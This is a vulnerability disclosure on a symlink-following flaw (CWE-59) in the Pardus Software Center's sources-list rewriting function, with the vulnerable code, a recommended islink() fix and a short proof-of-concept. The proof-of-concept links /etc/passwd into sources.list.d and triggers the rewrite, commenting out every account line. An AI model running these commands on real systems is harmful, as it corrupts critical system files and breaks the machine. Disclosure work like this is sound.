# Software Center — Missing Symlink Check in `correctsourceslist()`

| | |
|---|---|
| **Application** | Pardus Software Center (`pardus-software`) |
| **Component** | `src/SysActions.py` → `correctsourceslist()` |
| **Vulnerability** | No symlink check when rewriting `sources.list.d/` files → writes through a symlink to any file (e.g. `/etc/passwd`) |
| **CWE** | CWE-59 (Link Following), CWE-61 (Symlink Following) |
| **Severity** | High |
| **CVSS 3.1** | 7.1 — `AV:L/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` |
| **Target** | Pardus GNU/Linux 25 ("yirmibes"), `pardus-software` |
| **Status** | Reported via the official TEKNOFEST contest channel |
| **Discovered** | 2026-06-23 |

## Summary

`correctsourceslist()` rewrites files in `/etc/apt/sources.list.d/` to comment out
entries, but never checks whether a path is a **symlink** before opening it for
writing:

```python
with open(os.path.join(sdir, slist), "w") as swrite:
    swrite.writelines(commented)   # writes through a symlink to its target
```

Running as root, if a file in `sources.list.d/` is a symlink to a critical file, the
function writes the "commented" content **to the symlink's target**.

## Attack scenario

```bash
sudo ln -sf /etc/passwd /etc/apt/sources.list.d/test_poc.list
pkexec /usr/share/pardus/pardus-software/src/SysActions.py fixapt
head -5 /etc/passwd
# every line now begins with '#':
# #root:x:0:0:root:/root:/bin/bash
# #daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
```

`/etc/passwd` is corrupted — every account line is commented out, breaking the
system. The same technique targets any root-writable file. See
[`poc/symlink-passwd-corruption.sh`](poc/symlink-passwd-corruption.sh).

### Evidence

| File | Shows |
|------|-------|
| [`01-sources-list-symlink-setup.png`](evidence/01-sources-list-symlink-setup.png) | Planting the symlink in `sources.list.d/` |
| [`02-symlink-to-passwd.png`](evidence/02-symlink-to-passwd.png) | The symlink pointing at `/etc/passwd` |
| [`03-passwd-commented-out.png`](evidence/03-passwd-commented-out.png) | `/etc/passwd` after the run — every line commented |

## Recommended fix

Skip symlinks (`os.path.islink()`) before reading/writing files in
`sources.list.d/` — see [`code/fixed.py`](code/fixed.py) vs
[`code/vulnerable.py`](code/vulnerable.py):

```python
if os.path.islink(filepath):
    print(f"WARNING: skipping symlink: {filepath}")
    continue
```
